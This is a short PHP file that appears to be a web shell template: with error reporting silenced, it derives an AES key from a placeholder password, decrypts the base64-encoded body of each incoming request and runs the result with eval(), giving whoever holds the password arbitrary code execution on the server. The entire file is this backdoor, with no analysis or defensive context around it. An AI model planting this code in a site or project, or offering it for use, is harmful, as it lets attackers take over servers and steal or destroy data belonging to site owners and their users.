<?php
@error_reporting(0);
$k = substr(md5('{{PASSWORD}}'), 0, 16);
$d = base64_decode(file_get_contents('php://input'));
if ($d === false) exit('b64 failed');
$p = openssl_decrypt($d, 'AES-128-CBC', $k, OPENSSL_RAW_DATA, $k);
if ($p === false) exit('decrypt failed');
eval($p);
